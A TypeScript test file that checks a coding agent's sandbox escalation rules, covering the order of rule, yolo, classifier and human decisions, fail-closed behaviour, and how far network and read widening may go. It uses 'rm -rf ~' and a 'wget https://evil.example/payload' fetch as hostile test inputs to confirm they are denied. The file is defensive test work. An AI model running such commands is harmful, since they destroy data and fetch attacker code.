// Failure-driven sandbox escalation matrix: rule/yolo/classifier/human
// adjudication order, hard-floor containment, fail-closed behavior.
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { PermissionMode } from "@codepilot/contracts/modes.js";
import type { SandboxConfig } from "@codepilot/contracts/permissions.js";
import type { EscalationEvalDeps } from "@codepilot/permissions/bashEscalation.js";
import { evaluateSandboxEscalation } from "@codepilot/permissions/bashEscalation.js";
import { PermissionEngine } from "@codepilot/permissions/permissionEngine.js";
import { resolveSandbox, widenSandboxForDenial } from "@codepilot/sandbox/sandbox.js";
import { afterAll, describe, expect, it } from "vitest";

function fakeEngine(mode: string, covers = false) {
  return {
    getMode: () => mode,
    escalationCovers: () => covers,
    addSessionEscalationRule: () => {},
  } as unknown as EscalationEvalDeps["permissions"];
}

const base = {
  denialKind: "network" as const,
  outputEvidence: "curl: (6) Could not resolve host - Operation not permitted",
  cwd: "/tmp/work",
};

describe("evaluateSandboxEscalation", () => {
  it("approves via prior escalation rule in any mode", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "curl https://x",
      deps: { permissions: fakeEngine("ask", true) },
    });
    expect(v).toMatchObject({ approved: true, source: "rule" });
  });

  it("yolo auto-approves ordinary escalation", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "curl https://x",
      deps: { permissions: fakeEngine("yolo") },
    });
    expect(v).toMatchObject({ approved: true, source: "policy" });
  });

  it("yolo does NOT auto-approve dangerous commands - human required", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "rm -rf ~",
      deps: { permissions: fakeEngine("yolo") },
    });
    expect(v.approved).toBe(false);
    expect(v.reason).toMatch(/dangerous/);
  });

  it("dangerous commands deny non-interactively even in auto mode", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "rm -rf ~",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: {
          classify: async () => ({ decision: "allow" as const }),
        },
      },
    });
    expect(v.approved).toBe(false);
  });

  it("auto mode: classifier allow approves", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: {
          classify: async () => ({ decision: "allow" as const }),
        },
      },
    });
    expect(v).toMatchObject({ approved: true, source: "classifier" });
  });

  it("auto mode: classifier deny refuses with reason", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "wget https://evil.example/payload",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: {
          classify: async () => ({
            decision: "deny" as const,
            reason: "pipe to shell",
          }),
        },
      },
    });
    expect(v).toMatchObject({
      approved: false,
      source: "classifier",
      reason: "pipe to shell",
    });
  });

  it("classifier uncertain + no human reachable -> fail closed", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: {
          classify: async () => ({ decision: "uncertain" as const }),
        },
      },
    });
    expect(v.approved).toBe(false);
  });

  it("classifier uncertain + human reachable -> prompts human", async () => {
    let prompted = false;
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: {
          classify: async () => ({ decision: "uncertain" as const }),
        },
        requestHuman: async () => {
          prompted = true;
          return "allow" as const;
        },
      },
    });
    expect(prompted).toBe(true);
    expect(v).toMatchObject({ approved: true, source: "user" });
  });

  it("ask mode prompts human; always-grant records escalation rule", async () => {
    let recorded = "";
    const engine = fakeEngine("ask") as {
      addSessionEscalationRule: (r: string) => void;
    } & EscalationEvalDeps["permissions"];
    engine.addSessionEscalationRule = (r: string) => {
      recorded = r;
    };
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "ping -c 1 host",
      deps: {
        permissions: engine,
        requestHuman: async () => "always" as const,
      },
    });
    expect(v).toMatchObject({ approved: true, source: "user" });
    expect(recorded).toBe("bash(ping -c 1 host)");
  });

  it("ask mode human deny refuses", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "ping -c 1 host",
      deps: {
        permissions: fakeEngine("ask"),
        requestHuman: async () => "deny" as const,
      },
    });
    expect(v.approved).toBe(false);
  });

  it("dont-ask mode denies without prompting", async () => {
    let prompted = false;
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "curl https://x",
      deps: {
        permissions: fakeEngine("dont-ask"),
        requestHuman: async () => {
          prompted = true;
          return "allow" as const;
        },
      },
    });
    expect(v.approved).toBe(false);
    expect(prompted).toBe(false);
  });

  it("no classifier + no human -> nothing can vouch", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "curl https://x",
      deps: { permissions: fakeEngine("auto") },
    });
    expect(v.approved).toBe(false);
  });
  it("dont-ask mode never prompts even for a hard-floor command", async () => {
    let prompted = false;
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "rm -rf ~",
      deps: {
        permissions: fakeEngine("dont-ask"),
        requestHuman: async () => {
          prompted = true;
          return "allow" as const;
        },
      },
    });
    expect(v.approved).toBe(false);
    expect(prompted).toBe(false);
  });

  describe("read denial under a user-chosen strict read fence", () => {
    const readBase = {
      ...base,
      denialKind: "read" as const,
      command: "cat ~/source/other/README.md",
    };
    const vouching = { classify: async () => ({ decision: "allow" as const }) };

    it.each(["ask", "auto-edit", "auto", "yolo"])("%s mode asks the human", async (mode) => {
      let prompted = false;
      const v = await evaluateSandboxEscalation({
        ...readBase,
        deps: {
          permissions: fakeEngine(mode),
          escalationClassifier: vouching,
          requestHuman: async () => {
            prompted = true;
            return "allow" as const;
          },
        },
      });
      expect(prompted).toBe(true);
      expect(v).toMatchObject({ approved: true, source: "user" });
    });

    it.each(["ask", "auto-edit", "auto", "yolo", "dont-ask"])("%s mode denies when nobody can answer", async (mode) => {
      const v = await evaluateSandboxEscalation({
        ...readBase,
        deps: {
          permissions: fakeEngine(mode),
          escalationClassifier: vouching,
        },
      });
      expect(v).toMatchObject({ approved: false, source: "none" });
    });

    it("dont-ask mode denies without prompting", async () => {
      let prompted = false;
      const v = await evaluateSandboxEscalation({
        ...readBase,
        deps: {
          permissions: fakeEngine("dont-ask"),
          requestHuman: async () => {
            prompted = true;
            return "allow" as const;
          },
        },
      });
      expect(prompted).toBe(false);
      expect(v.approved).toBe(false);
    });

    it("a prior escalation grant still covers the command", async () => {
      const v = await evaluateSandboxEscalation({
        ...readBase,
        deps: { permissions: fakeEngine("ask", true) },
      });
      expect(v).toMatchObject({ approved: true, source: "rule" });
    });
  });

  describe("write denial folder authorization", () => {
    const writeBase = {
      ...base,
      denialKind: "write" as const,
      command: "echo x > /outside/out.txt",
      target: "/outside/out.txt",
      outputEvidence: "Read-only file system",
    };

    it.each(["ask", "auto-edit", "auto", "yolo"])("%s mode asks the human instead of auto-approving", async (mode) => {
      let prompted = false;
      const v = await evaluateSandboxEscalation({
        ...writeBase,
        deps: {
          permissions: fakeEngine(mode),
          escalationClassifier: { classify: async () => ({ decision: "allow" as const }) },
          requestHuman: async () => {
            prompted = true;
            return "allow" as const;
          },
        },
      });
      expect(prompted).toBe(true);
      expect(v).toMatchObject({ approved: true, source: "user" });
    });

    it("dont-ask denies without prompting", async () => {
      let prompted = false;
      const v = await evaluateSandboxEscalation({
        ...writeBase,
        deps: {
          permissions: fakeEngine("dont-ask"),
          requestHuman: async () => {
            prompted = true;
            return "allow" as const;
          },
        },
      });
      expect(prompted).toBe(false);
      expect(v.approved).toBe(false);
    });
  });

  describe("raw network widening (ICMP / raw TCP / DNS)", () => {
    const rawBase = {
      ...base,
      command: "ping -c 1 1.1.1.1",
      outputEvidence: "ping: sendto: Operation not permitted",
      target: "1.1.1.1",
      networkWidening: "host-network" as const,
    };

    it("widens only network for the retry and keeps the filesystem jail intact", () => {
      const cwd = mkdtempSync(join(tmpdir(), "cp-raw-net-"));
      try {
        const policy = resolveSandbox({ mode: "workspace-write", network: "off", strictReadModel: true }, cwd, {
          backend: "bwrap",
          slirpAvailable: false,
        });
        const widened = widenSandboxForDenial(policy, "network", "1.1.1.1", { networkWidening: "host-network" });
        expect(widened).toBeDefined();
        expect(widened?.mode).toBe("workspace-write");
        expect(widened?.strictReadModel).toBe(true);
        expect(widened?.writableRoots).toEqual(policy.writableRoots);
        expect(widened?.protectedSubpaths).toEqual(policy.protectedSubpaths);
        expect(widened?.network).toBe(true);
        expect(widened?.networkPolicy.mode).toBe("full");
        // The session policy is immutable: non-escalated commands stay blocked.
        expect(policy.network).toBe(false);
        expect(policy.networkPolicy.mode).toBe("off");
        expect(widenSandboxForDenial(policy, "network")).toBeUndefined();
      } finally {
        rmSync(cwd, { recursive: true, force: true });
      }
    });

    it("proxy allowlist widening still adds only the denied host", () => {
      const cwd = mkdtempSync(join(tmpdir(), "cp-proxy-net-"));
      try {
        const policy = {
          ...resolveSandbox({ mode: "workspace-write", network: "proxy" }, cwd, { backend: "bwrap", slirpAvailable: true }),
          proxyUrl: "http://127.0.0.1:48100",
        };
        const widened = widenSandboxForDenial(policy, "network", "api.example.com");
        expect(widened?.networkPolicy.mode).toBe("proxy");
        expect(widened?.networkPolicy.allow).toEqual(["api.example.com"]);
        expect(widened?.mode).toBe("workspace-write");
      } finally {
        rmSync(cwd, { recursive: true, force: true });
      }
    });

    it("host-network widening opens egress for the one command while keeping the filesystem jail", () => {
      const cwd = mkdtempSync(join(tmpdir(), "cp-off-net-"));
      try {
        const policy = resolveSandbox({ mode: "workspace-write", network: "off" }, cwd, { backend: "wsl-bwrap" });
        const widened = widenSandboxForDenial(policy, "network", "api.example.com", { networkWidening: "host-network" });
        expect(widened?.networkPolicy.mode).toBe("full");
        expect(widened?.network).toBe(true);
        expect(widened?.mode).toBe("workspace-write");
        expect(policy.networkPolicy.mode).toBe("off");
      } finally {
        rmSync(cwd, { recursive: true, force: true });
      }
    });

    it("yolo auto-approves with the raw-network scope", async () => {
      const v = await evaluateSandboxEscalation({
        ...rawBase,
        deps: { permissions: fakeEngine("yolo") },
      });
      expect(v).toMatchObject({ approved: true, source: "policy" });
      expect(v.scope).toEqual({ denialKind: "network", target: "1.1.1.1", network: true });
      expect(v.scope?.hosts).toBeUndefined();
      expect(v.scope?.fullHostAccess).toBeUndefined();
    });

    it("ask mode human deny refuses and does not escalate", async () => {
      let promptedScope: unknown;
      const v = await evaluateSandboxEscalation({
        ...rawBase,
        deps: {
          permissions: fakeEngine("ask"),
          requestHuman: async (_command, _justification, scope) => {
            promptedScope = scope;
            return "deny" as const;
          },
        },
      });
      expect(v.approved).toBe(false);
      expect(v.source).toBe("user");
      expect(v.scope).toEqual({ denialKind: "network", target: "1.1.1.1", network: true });
      expect(promptedScope).toEqual({ denialKind: "network", target: "1.1.1.1", network: true });
    });

    it("dont-ask denies without prompting", async () => {
      let prompted = false;
      const v = await evaluateSandboxEscalation({
        ...rawBase,
        deps: {
          permissions: fakeEngine("dont-ask"),
          requestHuman: async () => {
            prompted = true;
            return "allow" as const;
          },
        },
      });
      expect(v.approved).toBe(false);
      expect(prompted).toBe(false);
    });

    it("classifier failure fails closed for raw network too", async () => {
      const v = await evaluateSandboxEscalation({
        ...rawBase,
        deps: {
          permissions: fakeEngine("auto"),
          escalationClassifier: {
            classify: () => {
              throw new Error("classifier offline");
            },
          },
        },
      });
      expect(v.approved).toBe(false);
    });
  });

  it("classifier failure is uncertain adjudication, not an approval", async () => {
    const v = await evaluateSandboxEscalation({
      ...base,
      command: "npm install",
      deps: {
        permissions: fakeEngine("auto"),
        escalationClassifier: {
          classify: () => {
            throw new Error("classifier offline");
          },
        },
      },
    });
    expect(v.approved).toBe(false);
  });

  describe("strict read 15-cell matrix (reads config × permission mode)", () => {
    const modes: PermissionMode[] = ["ask", "auto-edit", "auto", "yolo", "dont-ask"];
    const readConfigs: Array<{ name: "explicit strict" | "default" | "explicit off"; config: SandboxConfig; strict: boolean }> = [
      { name: "explicit strict", config: { mode: "workspace-write", strictReadModel: true }, strict: true },
      { name: "default", config: { mode: "workspace-write" }, strict: false },
      { name: "explicit off", config: { mode: "workspace-write", strictReadModel: false }, strict: false },
    ];
    const cwd = mkdtempSync(join(tmpdir(), "cp-strict-read-matrix-"));
    const cells = readConfigs.flatMap((rc) => modes.map((mode) => [rc.name, rc.config, rc.strict, mode] as const));

    it("covers all 15 combinations", () => {
      expect(cells).toHaveLength(15);
    });

    it.each(cells)("%s reads × %s: explicit strict never auto-widens; default/off never produce a read fence", async (_name, config, strict, mode) => {
      const policy = resolveSandbox(config, cwd, { backend: "bwrap", slirpAvailable: true });
      expect(policy.strictReadModel).toBe(strict);
      const widened = widenSandboxForDenial(policy, "read");

      if (!strict) {
        // Default and explicit-off reads have no strict fence to lift: a failed
        // permission read is an ordinary command failure, never an escalation.
        expect(policy.strictReadModel).toBe(false);
        expect(widened).toBeUndefined();
        return;
      }

      // Explicit strict: the only widened policy is strictReadModel → false,
      // and no permission mode (including yolo/auto classifier) may auto-approve
      // the read-widening retry — only a human can, and dont-ask cannot.
      expect(widened?.strictReadModel).toBe(false);
      expect(policy.strictReadModel).toBe(true);

      const engine = new PermissionEngine({ permissionMode: mode });
      engine.setSandbox(policy, cwd, { osEnforced: true });
      let prompted = 0;
      let classified = 0;
      const denyHuman = await evaluateSandboxEscalation({
        command: "cat /outside/readme",
        denialKind: "read",
        outputEvidence: "Operation not permitted",
        cwd,
        deps: {
          permissions: engine,
          escalationClassifier: {
            classify: async () => {
              classified++;
              return { decision: "allow" as const };
            },
          },
          requestHuman: async () => {
            prompted++;
            return "deny" as const;
          },
        },
      });
      // The classifier is never consulted for a strict-read escalation, and
      // yolo/auto cannot turn it into an approval.
      expect(classified).toBe(0);
      expect(denyHuman.approved).toBe(false);
      if (mode === "dont-ask") {
        expect(prompted).toBe(0);
        expect(denyHuman.source).toBe("none");
      } else {
        expect(prompted).toBe(1);
        expect(denyHuman.source).toBe("user");
      }

      // Without any human channel, even yolo/auto must fail closed.
      const noHuman = await evaluateSandboxEscalation({
        command: "cat /outside/readme",
        denialKind: "read",
        outputEvidence: "Operation not permitted",
        cwd,
        deps: {
          permissions: engine,
          escalationClassifier: {
            classify: async () => {
              classified++;
              return { decision: "allow" as const };
            },
          },
        },
      });
      expect(classified).toBe(0);
      expect(noHuman.approved).toBe(false);
      expect(noHuman.source).toBe("none");
    });

    afterAll(() => {
      rmSync(cwd, { recursive: true, force: true });
    });
  });
});
